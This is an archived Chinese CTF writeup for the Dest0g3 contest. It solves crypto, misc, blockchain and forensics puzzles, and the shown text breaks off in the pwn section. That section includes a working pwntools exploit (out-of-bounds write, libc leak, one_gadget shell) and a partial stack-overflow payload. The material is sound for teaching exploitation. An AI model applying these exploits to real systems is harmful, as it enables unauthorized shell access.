---
title: Dest0g3 招新赛 Writeup by WDLJT - 问谛居 CTF Dest0g3 520 招新赛
author: wd-ljt
blog_name: 问谛居
blog_url: https://www.wd-ljt.com/
source_url: https://www.wd-ljt.com/post/0529/831.html
published_at: '2022-05-29'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags:
- Writeup
summary: 好不容易做完了这次招新赛，还是前前后后学了快一个星期，每天找人来教新东西，就顺便来写写 writeup，里面Misc、Blockchain、AI方向的题应该比较全，因为Web Pwn Reverse 比较菜都是现学现做的，欢迎各位师傅来看看博客呀~
license: 版权归原作者所有
content_hash: sha256:7b7a363cdac01dcf7e90e5cd788d6b5762df9f22afb681f84fbc3951d00fb9e4
---

> **原文标题**：Dest0g3 招新赛 Writeup by WDLJT - 问谛居 CTF Dest0g3 520 招新赛
> **作者 / 博客**：wd-ljt（[问谛居](https://www.wd-ljt.com/)）
> **原文链接**：<https://www.wd-ljt.com/post/0529/831.html>
> **发布日期**：2022-05-29 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# Dest0g3 招新赛 Writeup by WDLJT

[WDLJT](https://www.wd-ljt.com/post/author/wdljt)
•

2022-05-29
•
[CTF](https://www.wd-ljt.com/category/ctf) •
21637 阅读

## 前言

写不完了，要国赛了，先咕为敬，之后可能要拆成几个方向独立放出来，算了懒得拆了，加个目录吧

Table of Contents

- [前言](#htoc-)
- [AI](#htoc-ai)
  - [方向感想](#htoc-1)
    - [The correct flag](#htoc-the-correct-flag)
    - [OCR](#htoc-ocr)
- [BlockChain](#htoc-blockchain)
  - [方向感想](#htoc-11)
    - [Where the flag?](#htoc-where-the-flag)
    - [Easy predict](#htoc-easy-predict)
    - [Common found](#htoc-common-found)
- [Crypto](#htoc-crypto)
  - [baby RSA](#htoc-baby-rsa)
  - [baby AES](#htoc-baby-aes)
  - [ezDLP](#htoc-ezdlp)
- [Misc](#htoc-misc)
  - [Welcome to fxxking DestCTF](#htoc-welcome-to-fxxking-destctf)
  - [Pngenius](#htoc-pngenius)
  - [EasyEncode](#htoc-easyencode)
  - [StrangeTraffic](#htoc-strangetraffic)
  - [你知道js吗](#htoc-js)
  - [4096](#htoc-4096)
  - [EasyWord](#htoc-easyword)
  - [codegame](#htoc-codegame)
  - [Python_jail](#htoc-python-jail)
  - [被污染的二维码](#htoc-111)
  - [rookie hacker-2](#htoc-rookie-hacker-2)
  - [rookie hacker-1](#htoc-rookie-hacker-1)
  - [rookie hacker-3](#htoc-rookie-hacker-3)
- [Pwn](#htoc-pwn)
  - [ez_pwn](#htoc-ez-pwn)
  - [ez_aarch](#htoc-ez-aarch)
  - [dest_love](#htoc-dest-love)
  - [emma](#htoc-emma)
- [Reverse](#htoc-reverse)
  - [simpleXOR](#htoc-simplexor)
  - [hi](#htoc-hi)
  - [tttea](#htoc-tttea)
  - [ezmath](#htoc-ezmath)
  - [go](#htoc-go)
- [Web](#htoc-web)
  - [phpdest](#htoc-phpdest)
  - [EasyPHP](#htoc-easyphp)
  - [SimpleRCE](#htoc-simplerce)
  - [funny_upload](#htoc-funny-upload)
  - [EasySSTI](#htoc-easyssti)
  - [NodeSoEasy](#htoc-nodesoeasy)
  - [ezip](#htoc-ezip)
  - [easysql](#htoc-easysql)
- [结语](#htoc-1111)

## AI

### 方向感想

这个题目整个做下来，这个 AI 真的很像 Misc 我甚至怀疑是因为被丢到 AI 这个类里面导致很多人不敢去做或者说是没有任何想法。

#### The correct flag

其实当时打开第一个想法就是词频统计，毕竟他说的是 AI 怎么读，词频统计最后看下来啥都没有，那么我又尝试了把两个字符当做一个词继续去做，

先贴脚本

行吧原本想直接粘贴结果看来是不行了，

![AI-1-1](https://cdn-img.wd-ljt.com/2022/05/22/image-2022052219112378220e6e19ad979d3e2.png)

好吧看着有点乱，beauty 一下

![AI-1-2](https://cdn-img.wd-ljt.com/2022/05/22/image-202205221912376407ff6a0f8b4f9dc27.png)

之所以这样是因为我想更方便的统计每一个字符后所跟的第二个字符的最大值是哪一个

因为在查找 flag 头的时候发现了这个问题，De st 0g 3{

e 是 D 后出现的最多的，t 是 s 后面出现的最多的，所以我先统计出来看看能不能直接拼出一个 flag

```
87,l1,OR,oX,in,uT,5o,UX,Xb,kf,hP,Ad,nT,Ps,bz,ao,wH,EI,jV,mH,Cp,Rv,VO,BT,Zy,4K,vs,t0,LH,Hj,6Q,FR,pf,ri,zO,Kp,Qx,Je,fx,TW,yP,xo,GM,MR,cv,YH,{2,}D,NW,qS,Il,g3,Sd,Wq,dI,29,7N,98,es,De,st,0g,3{,1}
```

然后看到位于末尾的 es

瞬间知道怎么做了 De es st t0 0g g3 3{ 都符合这个规律

所以就理所应当的是个贪吃蛇

Dest0g3{2987NWqSdIl1}

成功的水到了一血

#### OCR

这个题也很万恶，我原本发现了 CRC 校验是有问题的，但是又想到这个是 AI 题应该不存在什么修改宽高的东西，然后用 PS 尝试还原了一下图片

![AI-2-1](https://cdn-img.wd-ljt.com/2022/05/22/image-20220522192157799e7a773ee2c3e5e25.png)

行吧，我懒得去 GitHub 找库了，就肉眼 OCR 吧，然后发现最后一排看不出来 E 和 F，我说可能需要穷举 2^10 次吧，问题不大，先打开试试

![AI-2-2](https://cdn-img.wd-ljt.com/2022/05/22/image-20220522192437722764882ddee019a05.png)

然后压缩了一个正常的 7z 末尾是 0000 ，行吧我去在确认下图片高度，结果，还真有东西，稍微处理了下

![AI-2-3](https://cdn-img.wd-ljt.com/2022/05/22/image-20220522192714464b2711032955016cf.png)

此时有个憨憨还没有意识到宽度也有问题，然后想到在 DAS 的某道题尝试翻倍宽度之后得到两个图像。肉眼 OCR 了一半，有些还是看不清楚，又去看了下，宽度一个一个的试了一下然后

![AI-2-4](https://cdn-img.wd-ljt.com/2022/05/22/SU67V3JJYPW0FYTI5JMd4d8b8c0cd97e445.png)

用 QQ 自带的 OCR 了一下

```
377ABCAF271C000451FCF397500200000000000062000000000000001D9C97C8E004D002485D0022194A676D2FDE351A055C168F9710364AE2D581126E378F3B4C47E15E2E80B74234B849430A221F40C086E06B24ADAAC47F32CB62CADD154B50723E65E50CDF99CC2B953916AD2204D70C15FB493BD4C2E1F93902FB3563190ACEE58CC01621BB2AAAB6EED8CE892FEF5F0927E2C4BCD7C188277D09D0357995A2FB65D31CD990853D7BAF52EAD8555920D1672B4A3B713917E98FB324AD225A3FA2AFAC1435FFE31ED0C0CEF0CA0B68C0CCCA81C458680D7C75139429D282984933F7ACFDFB127321D9F4EFC0FEAAE92F985D3C457E90AFBC4DA9D11B23E507A0953036A2EC1D75D69CD1F6A9F0790B1AB02D6C2AFFDF66A2E7E56A1070FBCD316813E12DF9E26FC4813D419792A65960D4D97EDFA7A978A0385C04CF36EFDE3B07DF9B9405253EAA838149910F2571FAA4A8E085D1567C5C17C9B3400F91FBFE6B47E052BA07097C9D77803D3A45E3477FE324603179C7CA6A128CDC0F7E834812618AD4C79934226637E9300C5595E355139A2ECF661A5F63750A6A0035ACF52417AF3A1C1FEA14471D074C27F81C719D98717F4ECD32918BD15C18AB93769E94DDEFD3B6FAF4DDD6628BA44BDEF574FCCD5589334EA8063D7B27A2F0600FC864D010A7F0CEC9B9395434878D01943887194342F9D34FC8F12DD4556ED5A5A36667F9319A0395DB9A445B94C44771B406F962B1CFC8535BA0D3EE3DDDEB876C95092AAB192B168A732F3A7B9E8156C403C583983F5527A0D6C5D6928481D56955474046D9FC17A2DE21F3D6FC4C69644E7C6A141BE948A417A33D62C6FF6DFAC702A0FC101748D9A9C64A6A0000010406000109825000070B010001212101000C84D100080A0196EAFE6000000501190A0000000000000000000011190044006500730074003000670033002E00740078007400000019020000140A0100B547E05F6654D8011506010020000000000000
```

还是有问题，但至少我能看到里面应该是 flag 的文件了

肉眼稍微（指半个小时）纠正了下

```
377ABCAF271C000451FCF397500200000000000062000000000000001D9C97C8E004D002485D0022194A676D2FDE351A055C168F9710364AE2D581126E378F3B4C47E15E2E80B74234B849430A221F40C086E06B24ADAAC47F32CB62CADD154B50723E65E50CDF99CC2B953916AD2204D70C15FB493BD4C2E1F93902FB3563190ACEE58CC01621BB2AAAB6EED8CE892FEF5F0927E2C4BCD7C188277D09D0357995A2FB65D31CD99C853D7BAF52EAD8555920D1672B4A3B713917E98FB324AD225A3FA2AFAC1435FFE31ED0C0CEF0CA0B68C0CCCA81C458680D7C75139429D282984933F7ACFDFB127321D9F4EFC0FEAAE92F985D3C457E90AFBC4DA9D11B23E507A0953036A2EC1D75D69CD1F6A9F0790B1AB02D6C2AFFDF66A2E7E56A1070FBCD316813E12DF9E26FC4813D419792A65960D4D97EDFA7A978A0385C04CF36EFDE3B07DF9B9405253EAA838149910F2571FAA4A8E085D1567C5C17C9B3400F91FBFE6B47E052BA07097C9D77803D3A45E3477FE324603179C7CA6A128CDC0F7E834812618AD4C79934226637E9300C5595E355139A2ECF661A5F63750A6A0035ACF52417AF3A1C1FEA14471D074C27F81C719D98717F4ECD32918BD15C18AB93769E94DDEFD3B6FAF4DDD6628BA44BDEF574FCCD5589334EA8063D7B27A2F0600FC864D010A7F0CEC9B9395434878D01943887194342F9D34FC8F12DD4556ED5A5A36667F9319A0395DB9A445B94C44771B406F962B1CFC8535BA0D3EE3DDDEB876C95092AAB192B168A732F3A7B9E8156C403C583983F5527A0D6C5D6928481D56955474046D9FC17A2DE21F3D6FC4C69644E7C6A141BE948A417A33D62C6FF6DFAC702A0FC101748D9A9C64A6A0000010406000109825000070B010001212101000C84D100080A0196EAFE6000000501190A0000000000000000000011190044006500730074003000670033002E00740078007400000019020000140A0100B547E05F6654D8011506010020000000000000
```

我的评价是折磨题

打开压缩包

```
RGVzdDBnM3szNDUxMjA5OC0zMzA5LTc3MTItODg2NS03ODM0NjAyMjE2NDd9
```

base64 转一下

Dest0g3{34512098-3309-7712-8865-783460221647}

## BlockChain

### 方向感想

因为这个题目部署在公链测试链上的所以我已经准备摆烂看其他人的 exp 然后重放一下（，结果前两道题都是非预期。

#### Where the flag?

这道题和之前 SJTUCTF 有出过私有链版本的这道题，因为私有链砍掉了很多 API 导致只能命令行交互，也看不到合约数据的位置，理论上他想要靠你的 mapping 计算。

<https://learnblockchain.cn/books/geth/part7/storage.html>

<https://solidity-cn.readthedocs.io/zh/develop/miscellaneous.html#:~:text=%E5%AD%98%E5%82%A8%E9%9C%80%E6%B1%82%E5%B0%91,%E4%B8%AD>

但是呢既然 API 没有被封掉，直接看全部 data 就行

![BC-1-1](https://cdn-img.wd-ljt.com/2022/05/26/image-202205261733252649cffe862ee2ac752.png)

#### Easy predict

predict 应该很像经典的 filp coin 但是呢，还是那句话 API 没有被封掉直接看 data 就行，但是呢可能是因为 mapping 的关系，顺序被打乱了，需要手动拼一拼

![BC-2-1](https://cdn-img.wd-ljt.com/2022/05/26/image-2022052617412745084c0c8f50ba0663f.png)

dbq，我懒了，甚至可能有漏的但是因为后面才写的有点忘了有没有其他的了，有的话再补吧(

#### Common found

本质上是一个 Re 或者说 Crypto

![BC-3-1](https://cdn-img.wd-ljt.com/2022/05/26/image-20220526175315306918e6f9e580cae4b.png)

原本想头铁，硬爆破，就是把爆破后需要的 key 在源字符串找，结果想太多直接，3 位就跑了快 2 分钟，而且最后还 not found 就放弃了，只能正攻了。那理论是我们拿到数据也是可以。

想一步到位但是还是太菜了，

![BC-3-2](https://cdn-img.wd-ljt.com/2022/05/27/image-202205262021496234849a3e3362c60c8.png)

行那我就偷个懒

Payload：

```
pragma solidity ^0.8.9;
​
​
contract turn {
​
    string private flag;
    address private owner;
​
    constructor(string memory _flag) {
        flag = _flag;
        owner = msg.sender;
    }
​
    function random() private view returns (uint) {
        return uint(
            keccak256(
                abi.encodePacked(
                    block.difficulty,
                    block.timestamp,
                    msg.sender,
                    block.coinbase))
                    );
    }
​
​
    function calculate() public pure returns(bytes1[200] memory) {
        //require(msg.value >= 5 ether);
        //bytes memory _flag = bytes(flag);
        //uint256 entropy = uint256(random() % _flag.length);
        uint256 i = 0;
        bytes1[200] memory result;
        //string[45] memory inputstring = ["0x6d","0xd4","0x33","0xb6","0xba","0x64","0xc5","0xdd","0xb7","0x5e","0x99","0x72","0xef","0xba","0x88","0xd2","0x6f","0x59","0x8a","0x08","0x89","0xac","0xf6","0xee","0xff","0x36","0x7e","0x32","0x27","0x90","0xbb","0x5e","0x54","0x8a","0x3f","0x74","0x1a","0xec","0xbe","0xad","0x8e","0x64","0x1a","0x2e","0x4a"];
        //bytes memory tmp;
        for (i = 0;i<94;i++){
            result[i] = bytes1(keccak256(abi.encode(i)));
        }
        return result;
    }
​
    function withdraw(address payable receipt) public payable {
        require (msg.sender == owner);
        receipt.transfer(address(this).balance);
    }
​
    receive() payable external{}
}
```

拿到 key 之后按照原本的合约，再异或下应该就行

![BC-3-3](https://cdn-img.wd-ljt.com/2022/05/26/image-202205262030097110b0f8e94b0594e78.png)

我就懒得写异或脚本了直接上 CyberChef 了

![BC-3-4](https://cdn-img.wd-ljt.com/2022/05/26/image-20220526204416042666a4840aacc8e72.png)

## Crypto

#### baby RSA

RSA 看起来不难，考点应该就是 Next_Prime 两个质数相近可以用 yafu 直接爆出来

![Crypto-1-1](https://cdn-img.wd-ljt.com/2022/05/26/image-202205262053337032f01c2a93d5d9644.png)

那 q p 都齐了那就直接解密

Payload：

```
import binascii
import gmpy2
p=165143607013706756535226162768509114446233024193609895145003307138652758365886458917899911435630452642271040480670481691733000313754732183700991227511971005378010205097929462099354944574007393761811271098947894183507596772524174007304430976545608980195888302421142266401500880413925699125132100053801973971467
q=165143607013706756535226162768509114446233024193609895145003307138652758365886458917899911435630452642271040480670481691733000313754732183700991227511971005378010205097929462099354944574007393761811271098947894183507596772524174007304430976545608980195888302421142266401500880413925699125132100053801973969401
n=p*q
e=65537
c=14181751948841206148995320731138166924841307246014981115736748934451763670304308496261846056687977917728671991049712129745906089287169170294259856601300717330153987080212591008738712344004443623518040786009771108879196701679833782022875324499201475522241396314392429412747392203809125245393462952461525539673218721341853515099201642769577031724762640317081252046606564108211626446676911167979492329012381654087618979631924439276786566078856385835786995011067720124277812004808431347148593882791476391944410064371926611180496847010107167486521927340045188960373155894717498700488982910217850877130989318706580155251854
​
​
phi=(p-1)*(q-1)
d=gmpy2.invert(e,phi)
m=pow(c,d,n)
print(hex(m))
print(binascii.unhexlify(hex(m)[2:].strip("L")))
```

Dest0g3{96411aad-032c-20a8-bc43-b473f6f08536}

#### baby AES

因为搜出来的基础解密脚本跑了半天没跑出来，直接用在线工具了

https://the-x.cn/cryptography/Aes.aspx

![Crypto-2-1](https://cdn-img.wd-ljt.com/2022/05/26/image-20220526210446825b925aad8421b1ac9.png)

#### ezDLP

参考 网鼎杯青龙组 You raise me up

直接改参数即可

```
c = 335215034881592512312398694238485179340610060759881511231472142277527176340784432381542726029524727833039074808456839870641607412102746854257629226877248337002993023452385472058106944014653401647033456174126976474875859099023703472904735779212010820524934972736276889281087909166017427905825553503050645575935980580803899122224368875197728677516907272452047278523846912786938173456942568602502013001099009776563388736434564541041529106817380347284002060811645842312648498340150736573246893588079033524476111268686138924892091575797329915240849862827621736832883215569687974368499436632617425922744658912248644475097139485785819369867604176912652851123185884810544172785948158330991257118563772736929105360124222843930130347670027236797458715653361366862282591170630650344062377644570729478796795124594909835004189813214758026703689710017334501371279295621820181402191463184275851324378938021156631501330660825566054528793444353
a = 199533304296625406955683944856330940256037859126142372412254741689676902594083385071807594584589647225039650850524873289407540031812171301348304158895770989218721006018956756841251888659321582420167478909768740235321161096806581684857660007735707550914742749524818990843357217489433410647994417860374972468061110200554531819987204852047401539211300639165417994955609002932104372266583569468915607415521035920169948704261625320990186754910551780290421057403512785617970138903967874651050299914974180360347163879160470918945383706463326470519550909277678697788304151342226439850677611170439191913555562326538607106089620201074331099713506536192957054173076913374098400489398228161089007898192779738439912595619813699711049380213926849110877231503068464392648816891183318112570732792516076618174144968844351282497993164926346337121313644001762196098432060141494704659769545012678386821212213326455045335220435963683095439867976162
b = 19
import sympy
flag=sympy.discrete_log(a,b,c)
import binascii
print(binascii.unhexlify(hex(flag)[2:]))
```

## Misc

#### Welcome to fxxking DestCTF

懒，不写了

#### Pngenius

拿到 png 先 steg 梭一下

![Misc-2-1](https://cdn-img.wd-ljt.com/2022/05/26/image-2022052621320982046eefb32e854d338.png)

那都这样说了，肯定还有个压缩包，直接复制 hex 手动提取，打开即可获得flag

Dest0g3{2908C1AA-B2C1-B8E6-89D1-21B97D778603}

#### EasyEncode

![Misc-3-1](https://cdn-img.wd-ljt.com/2022/05/26/image-20220526213408367c0f8bb431ed77648.png)

然后就直接 CyberChef 直接出结果

![Misc-3-2](https://cdn-img.wd-ljt.com/2022/05/26/image-20220526213645449950aabc87c081802.png)

Payload:

```
[{"op":"From Morse Code","args":["Space","Line feed"]},{"op":"From Hex","args":["Auto"]},{"op":"Unescape Unicode Characters","args":["\\u"]},{"op":"URL Decode","args":[]},{"op":"From Base64","args":["A-Za-z0-9+/=",true]}]
```

#### StrangeTraffic

打开流量包直接开始追踪流

![Misc-4-1](https://cdn-img.wd-ljt.com/2022/05/26/image-202205262139550422e643a6ae6273e6d.png)

看起来有点像爆破字符，那么替换后的字符应该是 flag ，看了下有点像 b64 解码之后发现有 flag 头部 Dest0[7 那我觉得应该就是这个思路，后面也跟着这个思路

几段收集下来 RGVzdDBnM3szMUE1QkVBNi1GMjBELUYxOEEtRThFQS0yOUI0RjI1NzEwOEJ9

base64解码之后 Dest0g3{31A5BEA6-F20D-F18A-E8EA-29B4F257108B}

#### 你知道js吗

拿到压缩包之后，解压才发现是个文档，直接不开文档了，打开 document.xml

复制应该是 base64 的字符串出来用 cyberchef 处理下

![Misc-5-1](https://cdn-img.wd-ljt.com/2022/05/27/image-202205262149109767d3605c50fcb726c.png)

看起来应该是 brain fuck

![Misc-5-2](https://cdn-img.wd-ljt.com/2022/05/27/image-202205262151122451e8b7a461f37b03d.png)

得到 flag Dest0g3{86facac9-0a5d-4047-b702-86cb37ab77b2}

#### 4096

打开网页，小游戏，直接开始翻源码，不过是谁家的图标能有 12MB 这不对吧，下载下来用 hex 打开

![Misc-6-1](https://cdn-img.wd-ljt.com/2022/05/26/image-20220526215505050429febd3f6de96c1.png)

往下拉直接看到压缩包了索性直接 foremost 了

看到了个压缩包，一个音频，先看音频

一开始有一段拨号声（最后也有一段）

因为写 wp 复现的时候有点嘈杂所以 中间那段 Robot36 转图片重新截图有点问题

![Misc-6-2](https://cdn-img.wd-ljt.com/2022/05/26/image-202205262201057800c02618af8e040ee.png)

实在太嘈杂两遍都不行，下面应该还有一段 flag：

这个意思是说 MD5 拨号电话

那么前后两段拨号音都有用了，耳朵硬听或者工具或者看频谱都行得到号码

MD5(138****5947)，好像是主办方的电话，打个码吧。

好吧考虑了一下还是不放 md5 结果了，不然就成开盒了。

估计是压缩包密码，试了一次确实是

![Misc-6-3](https://cdn-img.wd-ljt.com/2022/05/26/image-202205262206532950365b4af74b96e04.png)

一眼定*，gaps直接梭，跑了一会儿

![Misc-6-4](https://cdn-img.wd-ljt.com/2022/05/26/image-2022052622084734280206910636ab1e9.png)

自由组合一下，请注意，分清楚 I 和 l 不然巨坑

![Misc-6-5](https://cdn-img.wd-ljt.com/2022/05/26/image-202205262215068206d637d2e1679a306.png)

uuid 哪来的 h 自查了下

Dest0g3{ed4d114f-9ee4- 拿到了前半段 flag

既然有容器那么一定前端还是有东西的

![Misc-6-6](https://cdn-img.wd-ljt.com/2022/05/26/image-202205262218184849debaf2dadff7230.png)

10000 分拿 flag 后半段，我先拿走了

Congratulations, this is part of the flag: NGVlNy1iNjczLTk3MWQ4MWY4YjE3N30=.

套娃，行

4ee7-b673-971d81f8b177}

Dest0g3{ed4d114f-9ee4-4ee7-b673-971d81f8b177}

#### EasyWord

docm 先用 AOPR 爆破下密码

![Misc-7-1](https://cdn-img.wd-ljt.com/2022/05/28/image-202205282024206280740ccaf0ebb41b1.png)

网上有一篇类似的教程：<https://web.archive.org/web/20220527051425/https://icode.best/i/03443039651482>，为了防止站点跑路用 archive 备份了下

大部分我都参考的这里。

但是解宏密码的时候不太好使，另外找了个在线工具：<https://master.ayra.ch/unlock/>

然后跟着教程操作就行了，decode的关键部分是`"ｚΚjrШφεあ"`这个

然后凹了半天发现这个密码和教程一致，因为最后 decode 有点问题出不来

rarpassword:2zhlmcl,1hblsqt.

然后解压后得 flag

Dest0g3{VBScr1pt_And_Hashc4t_1s_g00d}

#### codegame

其实就是猜语言逻辑，没什么好说的不过后面有个 CODE!COUNTER 一开始没反应过来

Payload：

```
code = "THISISTHEPASSWORD"
msg = []
for i in range(len(code)):
    c = code[i]
    r = ord(c)
    r += -3
    if r < 65:
        r += 26
    msg.append(chr(r))
print(msg)
```

QEFPFPQEBMXPPTLOA

打开看到 AES ，没有其他东西，看看 doc 的压缩包，有个 fllllllllllag，打开发现 emoji 那应该就是 emojiaes

使用工具：<https://aghorler.github.io/emoji-aes/>

然后我猜了 1 个小时的 key 没猜出来，我觉得也没漏，KEYcode 最后想了想可能是双关，就去穷举偏移了，最后得到偏移是 4

![Misc-8-1](https://cdn-img.wd-ljt.com/2022/05/27/image-202205271047594872193073aa19f0799.png)

ASCII 码解码后得 flag{9f68f334-017a-4201-92df-dddcc145334d}

#### Python_jail

打开 hint ，发现说是隐藏的字符，那就先丢进 0 宽试一试

![Misc-9-1](https://cdn-img.wd-ljt.com/2022/05/26/image-20220526222731740723181b0974cf406.png)

whitespace 不知道是啥，估计是个 key

打开 password 一堆空格和 tab

![Misc-9-2](https://cdn-img.wd-ljt.com/2022/05/26/image-20220526222827081485b4ff00fb2c4a5.png)

哦原来 whitespace 是指的这个，丢到 dcode 里面跑一下

![Misc-9-3](https://cdn-img.wd-ljt.com/2022/05/26/image-20220526222932844d03fd479d8311c4e.png)

应该是压缩包密码（其实可以不用放 hint 出题人居然温柔了）

看到图片先试试 LSB

![Misc-9-4](https://cdn-img.wd-ljt.com/2022/05/26/image-20220526223142868cb332e7c0ea9aa61.png)

看到东西了 base64 解一下

flag{b5bcfc87-5ca6-43f1-b384-57d09b886ca9}

#### 被污染的二维码

这个题被喔恶心到了，主要是自己对 QRCode 了解不深，我以为扫出来 4 个字符是我自己没有复原好，结果过一段时间重新打开压缩包才发现还有另外一个 part。。

因为当时对了半天都没对上，然后我尝试反色了一下，结果大部分对上了，但是掩码对不上后来直接摆烂不管掩码了

![Misc-10-1](https://cdn-img.wd-ljt.com/2022/05/26/image-202205262234460898f393ddb780de3b5.png)

进入扫码模式

![Misc-10-2](https://cdn-img.wd-ljt.com/2022/05/26/image-2022052622371152412cb0293956e54d7.png)

然后用微信扫一扫，出来45cb

然后在这卡了半天，我以为没有其他信息了，是二维码没还原好（当时查了下二维码23*23二维码的容载上限应该是够flag的）然后才发现还有一半。。。

虽然肉眼看到最底下又多冒出了一个idat，因为前一个没满，必然有问题

最后还是用pngchecker扫了一下

chunk IDAT at offset 0x00057, length 2543 zlib: deflated, 32K window, fast compression chunk IDAT at offset 0x00a52, length 8478: EOF while reading data

看了看hex，看这个头，应该是zlib。这网站zlib都有，以后还有什么谁敢想

![Misc-10-3](https://cdn-img.wd-ljt.com/2022/05/29/https3A2F2Fs3-us-west-2.amazonaws.com2Fsecure.notion-static.com2Fb168b750-e803-4d65-8354-cdf391437b0c2FUntitled9253d99a0de57d05.png)

解了试了试，终于拿到密码了。坑人的是flag2的7z头，两个字节被调换了(af bc)，好在没有浪费太多时间。7z里面是个txt，习惯性拉hex看了下，有一些零宽字符，刚开始并不知道是怎么解出里面的信息的，直接把零宽去掉，然后cyberchef硬干，解出来是特殊的(?)base64

![Misc-10-4](https://cdn-img.wd-ljt.com/2022/05/29/https3A2F2Fs3-us-west-2.amazonaws.com2Fsecure.notion-static.com2F1c90c2df-870b-4390-9852-20c05ea5d1892FUntitledce6daec4e0b3f7a0.png)

后面才用工具 <http://330k.github.io/misc_tools/unicode_steganography.html> 解了下，原来里面写的是 N-ZA-M, 就是 rot13 的意思，配合二维码的四位，flag 就有了

#### rookie hacker-2

用 OSFMount 挂载下，因为没有装 ext4 的驱动（？），用 DiskGenius 看看吧

![Misc-11-1](https://cdn-img.wd-ljt.com/2022/05/27/image-2022052711524006763f95f4721027fc9.png)

毕竟是 docker 肯定是命令行执行，直接看 bashhistory

![Misc-11-2](https://cdn-img.wd-ljt.com/2022/05/27/image-202205271204243264d707080d7414025.png)

那应该就是 docker 的 IP ，Dest0g3{172.18.0.2_172.18.0.3}

#### rookie hacker-1

`/var/lib/docker/containers/*/config.v2.json` 打开看看, `StartedAt` `FinishedAt` `Created`三个字段就是时间，下面还有个`Name` 把 `/` 去掉就是名字，

![Misc-12-1](https://cdn-img.wd-ljt.com/2022/05/28/image-202205282006072516cc758b1fb9920b1.png)

Python Payload:

```
import hashlib

container1 = "project_work_web_1" + "2021-06-21_11:34:27" + "2021-06-21_11:48:56" + "2021-06-22_12:02:17" # 45b102b5
container2 = "project_work_db_1" + "2021-06-21_11:34:27" + "2021-06-21_11:48:55" + "2021-06-22_12:02:17" # 4db256d6
a = container1+container2
flag = "Dest0g3{" + hashlib.md5(a.encode()).hexdigest() + "}"
print(flag)

#Dest0g3{9c78287fc6292b46cec567202666bb03}
```

#### rookie hacker-3

看 python 项目真的没有什么头绪, 好像没有什么可以泄露的。

跑了半天 docker 结果半天起不来，然后看 `docker-compose.yml`，

后面有人秒题了想了想应该不会特别难，至少不用开 docker，又倒回去看了下

好像 mongo 是暴露端口的，就想 mongo 的数据库会不会泄露，

然后去`/var/lib/docker/volumes`翻了下 mongo 的数据文件在哪，看到几个比较大的.0结尾的文件，然后几个 volumes 都有，然后盲了一手

![Misc-13-1](https://cdn-img.wd-ljt.com/2022/05/28/image-20220528201558730667159d598172cef.png)

应该就是了, 交上去试了下，过了

但问题是到了最后我也不知道为什么这个文件泄露，Mongo 2 的版本我也看了没有什么 CVE ，确实就算我靶机拉起来了也不知道为什么泄露，后面可能得看出题人 wp 了。

## Pwn

#### ez_pwn

打开IDA查看，发现1配合2可以造成数组越界，

并且发现v1数组时储存在栈上的，

那么可以想到利用数组越界来覆盖栈上的返回地址为one_gadget来getshell

![pwn-1-1](https://cdn-img.wd-ljt.com/2022/05/28/image-16536158072118b38055fbf818202.png)

那么这个题就只差泄漏libc地址了

这个里要用到一个小trick,就是scanf在读入数字时如果输入“+”或“-”就会导致未初始化而导致内存泄漏（参考 NSSCTF 的 Round/Prize）

我尝试了一下，这里泄漏出来一个负数

![pwn-1-2](https://cdn-img.wd-ljt.com/2022/05/28/image-20220528171532538232ab6fd036be8ef.png)

![pwn-1-3](https://cdn-img.wd-ljt.com/2022/05/28/image-1653616455693d51153a1c5ad1113.png)

然后用计算器转一下，发现是libc中的地址

接着gdb distance算下偏移即可得到libc地址，最后由于输入的数据是"%d",最多为0x7fffffff,而one_gadget的地址又是0xf7开头的，所以需要转为负数

然后是~~出题人不当人系列~~没有给libc,我猜测出题人搭建远程的时候应该是用的Ubuntu原生镜像，拉了几个版本试了下（指几个小时），最后试出来是2.27 - 11.5版本

Payload：

```
from pwn import *

p = process("ez_pwn")
elf = ELF("ez_pwn")
#p = remote("node4.buuoj.cn",26444)
#p = remote("127.0.0.1",10000)
libc = elf.libc

def add(num):
	p.sendlineafter("choice:","1")
	p.sendlineafter("input num",str(num))

p.sendlineafter("array:","-1")
p.sendlineafter("choice:","1")
p.sendlineafter("input num","+")

p.sendlineafter("choice:","2")
p.recvuntil("sum = ")

a = int(p.recv(10))
libc_base = (struct.unpack('<I', struct.pack('<i', int(a)))[0]) -0xd354
success("libc_base :" + hex(libc_base))

success("li: " +hex(libc.sym['setbuf']))

one= [0x3cdea,0x3cdec,0x3cdf0,0x3cdf7,0x6749f,0x674a0,0x1357ae,0x1357af]
one_addr = libc_base + one[0]

success("one: " + hex(one_addr))

success("one: " + str(0xffffffff - one_addr -1 ))

for i in range(17):
	add("+")

add(-(0xffffffff - one_addr +1) )
#gdb.attach(p,"b * 0x80493FA")
#pause()
p.sendlineafter("choice:","4")

#add(1)

p.interactive()
```

![pwn-1-4](https://cdn-img.wd-ljt.com/2022/05/28/image-202205281944054769f198dbc06e15841.png)

#### ez_aarch

打开IDA一路跟进函数发现在sub_968处存在一个栈溢出

![pwn-2-1](https://cdn-img.wd-ljt.com/2022/05/28/image-1653617491639-thumbnail41b76db08f897727.png)

shift+f12一下，发现留有后门

![pwn-2-2](https://cdn-img.wd-ljt.com/2022/05/28/image-1653617576588-thumbnailccd80b78d3cc57dd.png)

虽然题目开启了pie，但是地址的后三位是不会变得，所以利用栈溢出直接覆盖返回地址得最后一位为`\x3c`即可

exp

```
from pwn import *
#io = process(["qemu-arm","-L", "./", "./stack"])
p=remote("node4.buuoj.cn",29316)
context.log_level='debug'
context.arch='arm'
payload = 'a'*40+<
p.sendafter("name:\n",payload)
p.interactive()
```

![pwn-2-3](https://cdn-img.wd-ljt.com/2022/05/28/image-20220528195352007ce8f2efea267f58d.png)

#### dest_love

IDA 看一下，发现存在格式化字符串漏洞，只要修改了dword_0x4010就能getshell

![pwn-3-1](https://cdn-img.wd-ljt.com/2022/05/28/pwn-3-112455f4745f4392d.png)

想先`aaa%p*n`算他的偏移，搞了半天才发现格式化字符串不在栈上

![pwn-3-2](https://cdn-img.wd-ljt.com/2022/05/28/image-1653619786045987c19d06fce6cde.png)

 行，直接搜索不在栈上的格式化字符串，现学

首先是泄漏地址

![pwn-3-3](https://cdn-img.wd-ljt.com/2022/05/28/image-1653620621423dca1cb910c461f2b.png)

可以看到第十个参数是栈地址，之前%p发现是程序地址

拿到这两个地址后就可以算出dword_0x4010的绝对地址，以及等下供我们操作的栈地址

